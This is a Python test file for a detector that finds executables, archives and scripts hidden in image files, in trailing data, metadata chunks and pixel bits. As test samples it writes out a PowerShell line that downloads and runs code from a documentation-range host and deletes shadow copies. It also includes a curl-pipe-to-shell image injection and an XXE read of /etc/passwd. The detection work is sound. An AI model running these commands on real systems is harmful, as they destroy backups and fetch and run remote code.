"""One file that is several things at once. Everything here is harmless: the "bad" part is the threat stand-in, or text that is never run."""
import base64, io, random, struct, sys, time, zipfile, zlib
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parent.parent))
import hide, malpeel  # noqa: E402

BAD = b"<html><script>var s=new ActiveXObject('WScript.Shell');s.Run('vssadmin delete shadows /all /quiet');s.Run('powershell -enc AAAA')</script></html>"
ch = lambda k, d: struct.pack(">I", len(d)) + k + d + struct.pack(">I", zlib.crc32(k + d))


def png(extra=b"", w=64, h=64, px=None, how=0):
    px = px or bytes((x * 3 + y * 5 + c * 40) & 255 for y in range(h) for x in range(w) for c in range(3))
    raw, up = b"", bytes(w * 3)
    for y in range(h):
        c = px[y * w * 3:(y + 1) * w * 3]
        left, corner = bytes(3) + c[:-3], bytes(3) + up[:-3]
        near = lambda a, b, e: min((abs(b - e), 0, a), (abs(a - e), 1, b), (abs(a + b - 2 * e), 2, e))[2]
        p = {0: bytes(len(c)), 1: left, 2: up, 3: bytes(a + b >> 1 for a, b in zip(left, up)), 4: bytes(map(near, left, up, corner))}[how]
        raw += bytes([how]) + bytes(a - b & 255 for a, b in zip(c, p))
        up = c
    return b"\x89PNG\r\n\x1a\n" + ch(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0)) + (ch(b"npLy", extra) if extra else b"") + ch(b"IDAT", zlib.compress(raw)) + ch(b"IEND", b"")


def exe():
    """A tiny, valid Windows program that only returns."""
    h = b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0" + struct.pack("<HHIIIHH", 0x14C, 1, 0, 0, 0, 224, 0x102)
    h += struct.pack("<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII", 0x10B, 1, 0, 512, 0, 0, 4096, 4096, 8192, 0x400000, 4096, 512, 4, 0, 0, 0, 4, 0, 0, 8192, 512, 0, 3, 0, 1 << 20, 4096, 1 << 20, 4096, 0, 16) + bytes(128)
    return (h + b".text\0\0\0" + struct.pack("<IIIIIIHHI", 1, 4096, 512, 512, 0, 0, 0, 0, 0x60000020)).ljust(512, b"\0") + b"\xc3".ljust(512, b"\0")


def zipped(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z: [z.writestr(n, d) for n, d in files.items()]
    return b.getvalue()


def scan(data, name="a.png"):
    r = malpeel.analyze(data, name)
    return r, [x["how"] for x in r["layers"]]


def test_a_plain_picture_is_left_alone():
    for data in (png(), png() + b"\0" * 5000, png(b"Copyright me, https://example.com"), png(how=4)):
        r, how = scan(data)
        assert r["score"] == 0 and not how


@pytest.mark.parametrize("front", [png(), b"GIF89a\1\0\1\0\0\0\0;", b"RIFF" + struct.pack("<I", 40) + b"WAVE" + bytes(36), struct.pack(">I4s4s", 24, b"ftyp", b"isom") + bytes(12) + b"\x11" * 900, b"ID3\3" + bytes(900)])
def test_a_program_or_zip_after_the_end(front):
    r, how = scan(front + exe())
    assert r["score"] >= 45 and any("Program hidden" in h for h in how)
    r, how = scan(front + zipped({"note.txt": b"hi"}))
    assert 30 <= r["score"] < 60 and any("Zip archive" in h for h in how)
    r, how = scan(front + zipped({"run.js": BAD[14:-16]}))
    assert r["score"] >= 60


def test_zip_with_addresses_from_the_start_of_the_picture():
    front, z = png(), bytearray(zipped({"a.txt": b"one", "b.txt": b"two"}))
    end = z.rfind(b"PK\5\6")
    size, off = struct.unpack("<II", z[end + 12:end + 20])
    i = off
    while z[i:i + 4] == b"PK\1\2":
        a, b, c = struct.unpack("<HHH", z[i + 28:i + 34])
        z[i + 42:i + 46] = struct.pack("<I", struct.unpack("<I", z[i + 42:i + 46])[0] + len(front))
        i += 46 + a + b + c
    z[end + 16:end + 20] = struct.pack("<I", off + len(front))
    at, blob = next(hide.zips(front + bytes(z)))
    assert at == len(front) and zipfile.ZipFile(io.BytesIO(blob)).read("b.txt") == b"two"


def test_a_picture_that_is_also_a_page():
    r, how = scan(png(b"\n" + BAD + b"<!--"), "a.html")
    assert r["score"] >= 60 and "Web page hidden in the picture.html" in how
    r, _ = scan(png(b"\n<html><h1>A game</h1></html><!--"))
    assert 30 <= r["score"] < 60                                       # odd, but nothing harmful in it


@pytest.mark.parametrize("how", range(5))
def test_programs_in_the_pixels(how):
    e, w = exe(), 64
    h = len(e) // (w * 3) + 1
    r, L = scan(png(w=w, h=h, px=e.ljust(w * h * 3, b"\0"), how=how))
    assert r["score"] >= 60 and "A Windows program hidden in the pixels" in L
    random.seed(1)
    bits = [b >> i & 1 for b in e for i in range(7, -1, -1)]
    h = len(bits) // (w * 3) + 1
    px = bytearray(random.randrange(256) for _ in range(w * h * 3))
    for i, v in enumerate(bits): px[i] = px[i] & 254 | v
    r, L = scan(png(w=w, h=h, px=bytes(px), how=how))
    assert r["score"] >= 60 and any("lowest bit" in x for x in L)


def test_scrambled_program_and_script_after_a_picture():
    e = b"MZ" + bytes(58) + struct.pack("<I", 128) + b"This program cannot be run in DOS mode".ljust(64, b"\0") + exe()[64:448] + exe()[512:]
    r, L = scan(png() + bytes(c ^ 0x5A for c in e))
    assert r["score"] >= 60 and any("scrambled" in x for x in L)
    r, L = scan(b"GIF89a/*" + b"\1" * 5 + b"*/=1;" + BAD[14:-16], "a.gif")
    assert r["score"] >= 45


SCRIPT = b"powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1'); vssadmin delete shadows /all /quiet\""
KEY = lambda b, k: bytes(c ^ k[i % len(k)] for i, c in enumerate(b))
JPG = b"\xff\xd8\xff\xe0\0\x10JFIF\0\1\1\0\0\1\0\1\0\0" + b"\xff\xda\0\x08\1\1\0\0\x3f\0" + bytes(range(1, 200)) * 4 + b"\xff\xd9"


@pytest.mark.parametrize("name,way", [("plain Base64", base64.b64encode), ("marked Base64", lambda b: b"<<BASE64_START>>" + base64.b64encode(b) + b"<<BASE64_END>>"), ("backwards Base64", lambda b: base64.b64encode(b)[::-1]), ("swapped letter", lambda b: base64.b64encode(b).replace(b"A", b"@")),
                                      ("hex", lambda b: b.hex().encode()), ("zlib", zlib.compress), ("one key", lambda b: KEY(b, b"Z")), ("long key", lambda b: KEY(b, b"SecretKey")), ("added", lambda b: bytes((c + 7) & 255 for c in b)), ("twice", lambda b: base64.b64encode(zlib.compress(b)))])
def test_scrambled_programs_after_a_picture(name, way):
    for front in (png(), JPG):
        r, L = scan(front + way(exe()))
        assert r["score"] >= 60 and any("program" in x.lower() or "Base64" in x for x in L), name


def test_scripts_in_the_notes():
    seg = lambda m, d: b"\xff" + bytes([m]) + struct.pack(">H", len(d) + 2) + d
    note = lambda k, d: png()[:33] + ch(k, d) + png()[33:]
    wide = base64.b64encode(SCRIPT.decode().encode("utf-16-le"))
    for data in (note(b"tEXt", b"Comment\0" + SCRIPT), note(b"zTXt", b"Comment\0\0" + zlib.compress(SCRIPT)), note(b"iTXt", b"Comment\0\1\0\0\0" + zlib.compress(SCRIPT)), note(b"iCCP", b"x\0\0" + zlib.compress(SCRIPT)),
                 JPG[:2] + seg(0xFE, SCRIPT) + JPG[2:], JPG[:2] + seg(0xE1, b"Exif\0\0junk\1\2" + wide) + JPG[2:], b"GIF89a\1\0\1\0\0\0\0\x21\xfe" + bytes([len(SCRIPT)]) + SCRIPT + b"\0;"):
        r, L = scan(data)
        assert r["score"] >= 60, (data[:60], r["why"])


def test_more_ways_to_use_pixels():
    e, w = exe(), 64
    size = lambda n: (n // (w * 3) + 9)
    back = lambda px: bytes(px[i + 2 - 2 * (i % 3)] if i - i % 3 + 2 < len(px) else px[i] for i in range(len(px)))
    base = lambda h: bytearray(random.Random(4).randbytes(w * h * 3))
    h = size(len(e))
    first = e.ljust(w * h * 3, b"\0")
    rows = [first[i:i + w * 3] for i in range(0, len(first), w * 3)]
    pics = {"backwards colors": back(first), "upside down": b"".join(rows[::-1]), "scrambled": KEY(first, b"key"), "after a gap": bytes(base(h))[:1500] + e + bytes(base(h))[1500 + len(e):], "script": SCRIPT.ljust(w * h * 3, b"\0")}
    for n in (2, 4):
        d = [e_ >> s & (1 << n) - 1 for e_ in e for s in range(8 - n, -1, -n)]
        H = size(len(d))
        px = base(H)
        for i, v in enumerate(d): px[i] = px[i] >> n << n | v
        pics[f"{n} bits"] = bytes(px)
    H = size(len(SCRIPT) * 3)
    px = base(H)
    for i, c in enumerate(SCRIPT + bytes(w)): px[i * 3 + 2] = px[i * 3 + 2] & 240 | c >> 4; px[i * 3 + 1] = px[i * 3 + 1] & 240 | c & 15
    pics["Invoke-PSImage"] = bytes(px)
    for n, px in pics.items():
        r, L = scan(png(w=w, h=len(px) // (w * 3), px=px[:len(px) // (w * 3) * w * 3]))
        assert r["score"] >= 60 and any("pixels" in x for x in L), n


def test_pictures_that_attack_the_viewer():
    svg = b'<svg xmlns="http://www.w3.org/2000/svg">%s</svg>'
    for name, data, least in (("a.png", b"push graphic-context\nfill 'url(https://127.0.0.1/x.jpg\"|curl http://203.0.113.9/a|sh\")'\npop graphic-context", 60), ("a.wmf", b"\1\0\x09\0\0\3" + bytes(12) + struct.pack("<IHHH", 10, 0x0626, 9, 22) + bytes(40), 60),
                              ("a.svg", b'<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]>' + svg % b"<text>&x;</text>", 30), ("a.svg", svg % b'<foreignObject><iframe src="http://203.0.113.9/"></iframe></foreignObject>', 30),
                              ("a.png", png()[:16] + struct.pack(">II", 60000, 60000) + png()[24:], 30)):
        assert scan(data, name)[0]["score"] >= least, name
    assert scan(svg % b'<rect width="9" height="9"/>', "a.svg")[0]["score"] == 0


def test_iso_that_starts_like_a_picture():
    iso = bytearray(png(b"x" * 100).ljust(0x8000, b"\0") + b"\1CD001\1\0" + bytes(4000))
    out, flags, outer = hide.find(bytes(iso), "png")
    assert outer == "picture" and flags[0][0] == 30 and out[0][1][:4] == bytes(4)


def test_pdf_attachments_are_scanned_but_not_held_against_it():
    r, how = scan(b"%PDF-1.4\n1 0 obj<<>>endobj\n" + zipped({"note.txt": b"hi"}), "a.pdf")
    assert any("Zip archive" in h for h in how) and r["score"] < 30


def test_eicar_is_named():
    r = malpeel.analyze(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "eicar.com")
    assert "EICAR" in r["label"] and "harmless" in r["label"]


def test_hostile_files_cannot_stall_or_break_it():
    random.seed(3)
    good = [png(b"\n" + BAD) + exe() + zipped({"a": b"b"}), png() + b"koly\0\0\0\4\0\0\2\0" + b"\xff" * 900, b"BM" + b"\xff" * 4000, png() + b"PK\5\6" * 50000, b"\xff\xd8\xff" + b"\xff\0" * 90000]
    fake = b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0" + bytes(60)
    good += [png(b"curl " * 40000), png() + base64.b64encode(zlib.compress(zlib.compress(zlib.compress(bytes(60_000_000))))), b"GIF89a\xff\xff\xff\xff\xf7\0\0" + bytes(768) + b"\x2c" + bytes(4) + b"\xff\xff\xff\xff\0\x08" + (b"\xff" + b"\0\1\4" * 85) * 900, b"II*\0\x08\0\0\0" + b"\xff" * 9000,
             b"RIFF\xff\xff\0\0WEBP" + b"ABCD\0\0\0\0" * 9000, b"\0\0\0\x18ftypisom" + bytes(12) + b"\0\0\0\x08free" * 9000]
    t = time.time()
    hide.find(png() + fake * 60000, "png")
    hide.find(png(w=50000, h=2, px=bytes(300000)), "png")
    for _ in range(1500):
        b = bytearray(random.choice(good))
        for _ in range(random.randrange(1, 12)): b[random.randrange(min(len(b), 6000))] = random.randrange(256)
        b = bytes(b[:random.randrange(1, len(b) + 1)]) if random.random() < .5 else bytes(b)
        hide.find(b, malpeel.kind_of(b))
    assert time.time() - t < 60
